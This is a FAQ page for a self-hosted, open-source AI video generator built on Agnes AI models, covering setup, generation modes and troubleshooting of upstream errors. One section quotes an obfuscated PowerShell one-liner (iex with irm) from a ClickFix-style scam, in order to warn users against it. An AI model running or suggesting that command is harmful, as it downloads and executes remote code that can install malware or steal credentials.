# ❓ FAQ

### Is Agnes Video Generator really free? Are there any hidden costs?

Yes, it is **completely free**. All AI model calls (Agnes Chat, Agnes Image, Agnes Video) are free of charge with no trial period, no watermarks, and no per-user quota. The free models share an upstream inference queue, which can be busy — that is capacity, not a paywall (see below). Edge TTS narration is also free and needs no extra API key. You only need a free API key from [Agnes AI](https://platform.agnes-ai.com) to get started.

### Is this a free AI video generator with no sign up?

There is no account or subscription for this project: it is an MIT-licensed app you self-host, with no credit card, no project-side signup and no per-user quota. You do need a free Agnes AI API key for the upstream models, and that key stays in your own config or environment. The free models use a shared queue (see the queue question below) — that is capacity, not a paywall.

### Are the free AI videos watermark-free?

Yes. The app adds no watermark and the output files stay on your machine. Commercial use depends on the upstream model's terms, so check those before publishing.

### Can I make free AI short videos for YouTube Shorts, TikTok or Reels?

Yes. Single-shot clip supports 21:9 / 16:9 / 4:3 / 1:1 / 3:4 / 9:16 at 720P, and Multi-shot story / Manuscript video stitch 1–30 shots into a longer narrated video with subtitles. Note the known 9:16 rotation defect on 2.5-series models; 16:9 and 3:4 are safe.

### Is "Agnes Video" the same as this GitHub repository?

No. [Agnes AI](https://platform.agnes-ai.com) provides the free models (`agnes-video-2.5-flash` is often called "Agnes Video"). This repository — the usual result for "agnes video generator github" — is an independent MIT-licensed app built on those models. The optional `agnes-video` agent skill lives in a separate repository.

### What is long task mode, and what changed in v8.2.0?

v8.2.0 (2026-11-19) turned waiting on a saturated free queue into a controllable setting: fast retry can chain rounds automatically, long task mode replaces the fixed retry cap with a cumulative wait budget (60 minutes by default), and fatal errors (bad key, rejected parameter, moderation block) stop immediately with a specific reason. Task types were also renamed to Single-shot clip and Multi-shot story. See the [release notes](release-notes/release_notes_v8.2.0.md).

### Do I need a GPU to run this AI video generator?

No. All AI compute runs in the cloud via Agnes AI's free API. You just need a regular laptop or desktop computer that can run Python 3.10+ and ffmpeg. No GPU, no high RAM, no special hardware required.

### How is this different from Runway, Pika, or Sora?

Unlike commercial AI video tools that use subscriptions or credit / per-second billing (check each vendor's current plan), Agnes Video Generator is completely free and open-source (MIT). It offers built-in multi-scene pipelines, free AI narration, auto subtitles, and a digital anchor — features that require third-party tools or manual editing elsewhere. See the [comparison table](../../README.md) in the README for details.

### What video generation modes are supported?

Six task types: **Single-shot clip** (formerly Simple Video; one 4–12 s clip with full parameter control), **Multi-shot story** (formerly Creative Video; AI story → 1–30 shots with narration), **Manuscript video** (long text → auto-split → narrated video), **Digital anchor** (AI anchor with TTS or model-native lip-sync audio), **Poetry video** (a poem → per-line scenes → recitation + timed subtitles), and **Simple image** (text-to-image / image-to-image in one call). The free `agnes-video-2.5-flash` model outputs 4–12 s clips at 720P; generation options include text-to-video, image-to-video, first/last frames, up to 5 reference images on Flash (8 on 2.5) and reference audio.

### Can I use my own images as references?

Yes. You can upload reference images for character or scene consistency across scenes, use custom end frames for precise visual transitions, or choose img2img to auto-generate end frames from your reference. Reference images are supported in Creative Video, Manuscript Video (mapped per paragraph to guide i2v framing), and Digital Anchor modes.

### What languages does the UI support?

The Web UI supports 22 languages: 中文, English, Deutsch, Français, Nederlands, Español, Português, Italiano, Русский, 日本語, 한국어, Bahasa Melayu, Bahasa Indonesia, العربية, Türkçe, Tiếng Việt, ไทย, Tagalog, हिन्दी, فارسی, বাংলা, اردو. Subtitles are generated in the source text language, with built-in font fallback for CJK, Arabic / Persian / Urdu (RTL), Thai, Devanagari and Bengali scripts.

### Can I run this with Docker?

Yes. Pre-built images are published to both [GHCR](https://github.com/lcy362/agnes-video-generator/pkgs/container/free-short-video) and [Docker Hub](https://hub.docker.com/r/lcy362/free-short-video). Just pull the `latest` tag and run — no Python or ffmpeg installation needed. See **[Option B: Docker](./getting-started.md#option-b-docker-no-pythonffmpeg-required)** in Getting Started for the full command and volume mount instructions.

### Can I host this on my own server?

Absolutely. The project is designed for self-hosting. Just clone the repo, run `./start.sh`, and the server starts on `http://localhost:8765`. No external dependencies, no cloud lock-in. See the [Quick Start](./getting-started.md) section.

### Can an AI agent operate this project for me?

Yes — it was designed for that. Install the standalone **[`agnes-video` skill](https://github.com/lcy362/agnes-video-generator-skills)**: it installs the service under `~/.agnes-video` on demand, generates the video, delivers the file, diagnoses failures and — with your agreement — fixes a real defect and opens a PR. You never clone this project or memorise a command; you describe the outcome. (The repository still ships [`AGENTS.md`](../../AGENTS.md) for changing its code.) Full guide: **[Let an AI Agent Operate This Project](./agent-operations.md)**.

### I use several AI agents — how do I keep the skill in sync?

Register the skill repository once in [flint](https://github.com/lcy362/flint), a local-first skills manager: it keeps the skill in one place and symlinks or copies it into every agent and project directory you use, so a new agent is one toggle away. It runs entirely locally — no cloud, no account, no telemetry. Install with `npx flint-skills-hub` (UI on `http://localhost:8787`). See [Let an AI Agent Operate This Project](./agent-operations.md) for the whole picture.

### What should I do when generation fails?

Most failures are caused by **transient factors** such as model service fluctuations, network timeouts, or rate limiting. In the in-app **failure panel**, click **Retry Task** first — the task resumes from the failed step (checkpoint-based), and most cases recover on their own without resubmitting.

If it still fails after several retries (≥ 2), the feedback area **auto-expands**, letting you copy the diagnostic info in one click and jump to a pre-filled GitHub Issue — no need to describe your environment manually.

### The task sits at 0% for a very long time, then fails. Is my setup broken?

Usually not. For free video models such as **Video 2.5 Flash, Agnes keeps a shared inference queue that can stay saturated for 10+ minutes** — during that window every submission is rejected with `503 video_queue_full` (the raw message is `video queue is full, please retry later (request id: …)`) and *no* job is created (nothing is consumed, nothing is lost). This is Agnes-side capacity, not your prompt or configuration.

As of **v7.0**, the app handles this explicitly:

- A queue-full rejection no longer counts against the normal retry budget. It moves to a **dedicated retry track** (up to 15 retries by default, configurable via `AGNES_VIDEO_BUSY_RETRY_ATTEMPTS`). The first retry fires immediately ("hug the rate limit": timing is handed to the token bucket, so the real interval is the bucket's own quota), and subsequent retries are spaced 30–60s apart.
- The progress panel names the cause and keeps the raw error visible, e.g. `Agnes 视频队列已满（HTTP 503 · video_queue_full），正在排队重试（第 3 次 / 已等 5 分钟）。建议错峰重试或稍后再试。` / `Agnes video queue is full (HTTP 503 · video_queue_full), retrying (attempt 3 / waited 5 min). Please retry later, ideally off-peak.`
- Only when those retries are exhausted do you get a failure — and the message names Agnes, quotes the raw `HTTP 503 · video_queue_full`, and tells you to **retry later / off-peak or switch model**, instead of a generic `HTTP 503: server error`.

**What you can do:** retry during off-peak hours, add more API keys (each key has its own quota), or switch on **fast retry** / **long task mode** (v8.2.0) from the progress page. Long task mode replaces the fixed retry cap with a cumulative wait budget (60 minutes by default), and fast retry can chain rounds automatically.

### I get `403 insufficient_user_quota` ("remaining: $0.000000") right at the start

That is Agnes rejecting the submission because **the video model your app is set to needs a paid balance**, and the account behind your key has **$0**. No job was created, so nothing was generated and no quota was consumed — retrying is free.

The two models behave differently:

- `agnes-video-2.5-flash` — free (limited time), 720P, 4–12s. Works at a $0 balance.
- `agnes-video-2.5` — paid (720P $0.025/s · 1080P/1K $0.04/s · 2K $0.055/s). At a $0 balance every submission is rejected with exactly this 403.

**What you can do:** open the settings and switch the video model to `agnes-video-2.5-flash`, then click **Retry Task** — the task resumes at the video step and keeps your script and scene descriptions. Only top up and stay on `agnes-video-2.5` if you actually need 1080P/1K/2K output. Retrying without changing the model fails the same way every time: this rejection is deterministic, not a temporary hiccup.

### I get `402 Payment Required` / `Insufficient Balance`

That rejection comes from a **third-party text provider you configured yourself** — not from Agnes, and not from the app. If you switched the text provider to an external service (e.g. DeepSeek) under *Text model providers*, then every text call (story, scene descriptions) goes to that service; when its account has no balance, it answers `402 Payment Required` (`insufficient_balance_error`). The task stops at its first step: nothing was generated and no quota was consumed, so retrying is free.

What you can do:

1. Top up that provider's account, then click **Retry Task** to resume from the same step.
2. Or switch the provider back to the built-in **Agnes (built-in)** — free, no key of your own needed — save, and retry.
3. If you want to keep using that provider, make sure the key, the base URL and the account all belong to the same provider account and that it has balance.

Without switching provider or topping up, retrying reproduces the same `402` every time.

### Generation timed out after ~15 minutes with "inference not finished after 15 minutes"

That message comes straight from the upstream inference backend. Agnes applies a **~15-minute hard cut-off per inference** — once a job trips it, the task is marked `failed` with that exact message and **waiting longer will not produce a video**. It is not a "needs more time" situation.

Since **v7.0**, self-hosted installs surface this verbatim instead of hiding it:

- The failure message keeps the upstream text and appends the upstream code, e.g. `Video generation failed: ComfyUI internal error: inference not finished after 15 minutes (code=500)`.
- `error_logs/*.json` stores `message` (readable text) plus the `code` — no more raw dict literals.

> **Why does self-hosting show a real error while the online demo just says "timed out"?** The demo applies its own client-side timeout earlier and rewrites the reason; self-hosting polls long enough (default 1800s, `AGNES_VIDEO_POLL_TIMEOUT`) to receive the genuine terminal state. A real error message is a *feature*: it tells you the difference between "not queued yet" and "queued but stuck". See `docs/dev/agnes_video_upstream_behavior.md` for the raw measurements.

### Why is my Video 2.5 Flash portrait (9:16) video lying on its side?

Known **upstream defect** (reported 2026-09): with `aspect_ratio=9:16` the API returns a portrait *container* (720×1280) but the pixels are a landscape composition rotated 90°, and there is no rotation metadata to correct it automatically. `16:9` and `3:4` are unaffected. Multi-scene pipelines carry the rotated frames into concatenation and subtitles, so the final video also looks sideways.

Two ways out:

1. **Avoid it (zero risk, default)**: pick `16:9` (or `3:4`). Since v7.0 the app shows an explicit hint when you select 9:16 on a 2.5-series model.
2. **Let the app fix it**: set `AGNES_FIX_V25_PORTRAIT_ROTATION=1` before starting. After download the app detects the signature (landscape inference size in a portrait container) and transposes the clip once (`ffmpeg transpose=2`), logging `[UpstreamRotate]`. This is opt-in because it would over-rotate the day upstream fixes the bug.

### The online demo offers a model or resolution that my local install doesn't have

The **model list** is fetched live from the API, so a newly released model shows up in your dropdown as soon as upstream publishes it. But the **capability table** (which resolutions, durations and modes that model accepts) is shipped with each release — an older install can therefore list a model it doesn't fully understand.

Since **v7.0**:

- Models that the current version has no capability entry for are marked with `⚠` in the dropdown plus an explicit notice: *"This model is not adapted in the current version; generation may misbehave. Please upgrade and retry."* They are no longer silently submitted with the old v2.0 pixel protocol.
- The app version is shown in the page footer and returned by `GET /api/models` (`app_version`), so you can tell at a glance whether you are on an old build.

Upgrade with either:

```bash
git pull && ./start.sh                                  # source install
docker compose pull && docker compose up -d             # Docker install
```

Quality differences between the demo and your install usually come from **model generation** itself rather than a setting you missed. `Video 2.5 Flash` is now the default video model, matching the online demo.

### Generation worked for a long time, then failed at the last step with `getaddrinfo failed` / `[Errno 11004]`

This is a **local DNS problem on your machine**, not a generation failure. Prompts and jobs go to the API endpoint, but the finished media is served from a separate output domain (`cos-platform-outputs.agnes-ai.cn` for videos, `platform-outputs.agnes-ai.space` for images). If your resolver cannot resolve that output domain, the job is already done on the server side while your machine cannot pull the file back — so the run dies right at download time and every retry dies at the same place.

Check in this order:

1. Switch to a resolver that can reach the domain. In mainland China, `223.5.5.5` (AliDNS) or `119.29.29.29` (DNSPod) work; abroad, `1.1.1.1` or your ISP resolver is fine.
2. Turn off DNS hijacking from a VPN or proxy client, and check hosts-file entries or security software that blocks unfamiliar domains.
3. Flush the local resolver cache (`ipconfig /flushdns` on Windows, `sudo dscacheutil -flushcache` on macOS) and reload the page.
4. Click **Retry Task**. The generated video id is kept in the task directory, so the task resumes from the failed step and only re-fetches the file — no resubmission, no extra quota.

As of **v6.4.8**, the failure panel labels this class of error explicitly (a `网络诊断` / network-diagnosis message naming the domain that failed to resolve) instead of showing an opaque `RetryError[...]`, and the pre-filled Issue now reports the step that actually failed.

### Why do I get `401` / "invalid token" errors even though my API key looks correct?

The service rejected the key. Changing the prompt or duration won't fix it. Check the provider for the **failed step**: a manuscript can fail while generating scene descriptions with the text model, before video generation starts.

1. In **Settings → API keys**, try one active Agnes key. Copy it in full and manually select the site that issued it: `apihub.agnes-ai.com` (International) or `api.agnes-ai.cn` (China). One expired or mismatched key in a rotation can cause intermittent failures.
2. Keys supplied through `.env` or environment variables use the **global default domain**, not the per-key selector. Check that setting too.
3. If you selected Agnes but the error names Infistar, upgrade to **v8.3.11 or later**. Older versions could route requests to Infistar when both providers had the same key saved. Use separate keys issued by each provider. If a key went to the wrong provider, revoke and replace it at the issuing site.
4. Save your settings and choose **Retry Task**. If it still fails, report the app version, failed step, provider and domain. Never post an API key.

### What does `input audio is invalid or unsupported` mean?

The service couldn't use the audio input. For Agnes Video 2.5 or 2.5 Flash, try a single **2–12 second** clip in **Image/audio reference** mode. Open its URL in a private browser window: it should play or download the audio directly without signing in, not open a sharing page. Don't make private recordings public for troubleshooting.

To isolate the problem, remove the audio links and tags such as `<Audio 1>` from the prompt. If no reference images remain, switch to **Text to video**. Test in a new task, which may incur charges on a paid model. If the error appears without any audio, share the task ID, model, mode and app version, not the recording or private URL.

### Can I get a video by posting my prompt in a GitHub Issue?

No. This project is a **self-hosted application**, not a hosted generation service — maintainers don't run jobs for you, so a prompt pasted into an Issue (or a comment) produces nothing and gets closed as invalid. Use one of the two real entry points instead:

- **Run it yourself**: `./start.sh` (or Docker / npm), then open `http://localhost:8765` and enter your prompt in the app. See [Getting Started](./getting-started.md).
- **Try it online, no install**: the free browser demo at [video.lichuanyang.top/demo](https://video.lichuanyang.top/demo) — it runs entirely in your browser with your own Agnes API key.

Please keep Issues for what they are for: **bug reports** (error message, task type, failed step — the in-app failure panel fills all of that in for you) and **feature requests**. If a prompt gives you poor results *inside the app*, that is a prompting/model question — include the prompt, mode, model and resolution you used and we'll take a look.

### A comment on a GitHub Issue told me to run a PowerShell command — is that official?

No. Maintainers never ask you to paste commands into PowerShell, Terminal, or "Run" to fix a task. Comments that look like this are **not from us**, even when they claim to be "the same fix that worked for me":

```powershell
iex (irm ("sf{0}scan.{1}bs" -f "c","s"))
```

This is a classic **ClickFix-style scam**: `irm` downloads a script from an unfamiliar domain and `iex` executes it immediately, which can install malware or steal credentials. Never run it, and do not copy the link into a browser either.

What to do instead:

- Treat any "run this command" reply as hostile unless it comes from the repository maintainer in an official guide.
- Use the in-app failure panel (Copy Diagnostic Info / Report a problem) or reply here with the version, task type, failed step, error text and Task ID.
- If you already ran such a command, disconnect from the network, run a full antivirus scan, and change the passwords/tokens stored on that machine.

We hide such comments as spam when we find them. If you see one, please report it to GitHub as abuse.

### Can I open the app from another device? Is it safe to expose it?

Not by default. Recent versions listen on `127.0.0.1` only, so other machines cannot connect. To use it from a phone or another computer on your LAN, start it with `HOST=0.0.0.0` (Docker publishes the port explicitly; the npm launcher also has `--host`).

The app has **no login**. Anyone who can reach the port can change settings, use your configured API keys and spend their quota. Only do this on a network you trust. For anything beyond your own LAN, put it behind a reverse proxy that adds authentication and HTTPS, and set `AGNES_ALLOWED_ORIGINS` if the proxy rewrites the `Host` header. See [SECURITY.md](../../SECURITY.md) for details.

### How do I get help or report issues?

Feedback is available both in-app and on the official site:

- **In-app one-click reporting**: when a task fails, the failure panel offers **Copy Diagnostic Info** and **Open a GitHub Issue** buttons, automatically attaching the app version, task type, failed step, error message, and retry count to help maintainers pinpoint the problem.
- **Official site / GitHub**: you can also visit the [GitHub Issues](https://github.com/lcy362/agnes-video-generator/issues) page to check existing reports or open a new one. For AI-agent-assisted deployment, debugging and changes, the repository's AI guide starts at `AGENTS.md` and loads role-specific docs on demand.

> 💡 Tip: before submitting an issue, try retrying as described in "What should I do when generation fails?" to reduce duplicate reports of transient failures.
